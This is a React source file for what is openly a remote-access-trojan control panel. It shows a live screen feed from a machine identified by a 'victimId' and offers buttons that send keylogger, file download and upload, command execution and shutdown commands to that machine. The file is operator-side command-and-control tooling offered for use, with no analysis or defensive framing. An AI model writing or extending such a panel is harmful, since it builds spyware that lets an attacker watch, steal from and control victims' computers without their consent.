// ControlPage.jsx
import React, { useState, useEffect } from 'react';
import { Pin, Screenshot, Keyboard, HardDrive, Upload, Terminal, Power } from 'lucide-react';

const ControlPage = ({ victimId, setView }) => {
  const [pinnedCommands, setPinnedCommands] = useState(['Screenshot', 'Keylogger']);
  const [allCommands, setAllCommands] = useState([
    'Screenshot', 'Keylogger', 'File Download', 'File Upload', 'Execute Command', 'Shutdown'
  ]);
  const [screenImage, setScreenImage] = useState(null);

  // Simulate live screen updates
  useEffect(() => {
    const interval = setInterval(() => {
      // In real app, fetch latest screenshot from backend
      setScreenImage(`/api/screenshots/${victimId}/latest`);
    }, 2000); // 5 FPS approx
    return () => clearInterval(interval);
  }, [victimId]);

  const handleCommand = (cmd) => {
    fetch(`/commands/${victimId}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ command: cmd })
    });
  };

  const togglePin = (cmd) => {
    if (pinnedCommands.includes(cmd)) {
      setPinnedCommands(pinnedCommands.filter(c => c !== cmd));
    } else {
      setPinnedCommands([...pinnedCommands, cmd]);
    }
  };

  const renderIcon = (cmd) => {
    switch(cmd) {
      case 'Screenshot': return <Screenshot size={16} />;
      case 'Keylogger': return <Keyboard size={16} />;
      case 'File Download': return <HardDrive size={16} />;
      case 'File Upload': return <Upload size={16} />;
      case 'Execute Command': return <Terminal size={16} />;
      case 'Shutdown': return <Power size={16} />;
      default: return null;
    }
  };

  return (
    <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
      {/* Screen Viewer */}
      <div className="lg:col-span-2 bg-black rounded-lg overflow-hidden relative">
        {screenImage ? (
          <img src={screenImage} alt="Live Screen" className="w-full h-auto" />
        ) : (
          <div className="h-64 flex items-center justify-center text-gray-500">Connecting...</div>
        )}
      </div>

      {/* Command Center */}
      <div className="bg-white dark:bg-gray-800 p-4 rounded-lg shadow">
        <h3 className="font-bold mb-4">Command Center</h3>
        
        {/* Pinned Commands */}
        <div className="mb-4">
          <h4 className="text-xs uppercase text-gray-500 mb-2">Pinned</h4>
          <div className="flex flex-wrap gap-2">
            {pinnedCommands.map(cmd => (
              <button 
                key={cmd}
                onClick={() => handleCommand(cmd)}
                className="flex items-center gap-2 px-3 py-2 bg-blue-100 dark:bg-blue-900 text-blue-800 dark:text-blue-200 rounded-full text-sm hover:bg-blue-200"
              >
                {renderIcon(cmd)}
                {cmd}
                <Pin size={12} className="ml-1 cursor-pointer" onClick={(e) => { e.stopPropagation(); togglePin(cmd); }} />
              </button>
            ))}
          </div>
        </div>

        {/* All Commands */}
        <div>
          <h4 className="text-xs uppercase text-gray-500 mb-2">All Commands</h4>
          <div className="flex flex-wrap gap-2">
            {allCommands.filter(cmd => !pinnedCommands.includes(cmd)).map(cmd => (
              <button 
                key={cmd}
                onClick={() => handleCommand(cmd)}
                className="flex items-center gap-2 px-3 py-2 bg-gray-200 dark:bg-gray-700 rounded-full text-sm hover:bg-gray-300 dark:hover:bg-gray-600"
              >
                {renderIcon(cmd)}
                {cmd}
                <Pin size={12} className="ml-1 cursor-pointer" onClick={(e) => { e.stopPropagation(); togglePin(cmd); }} />
              </button>
            ))}
          </div>
        </div>
      </div>
    </div>
  );
};

export default ControlPage;
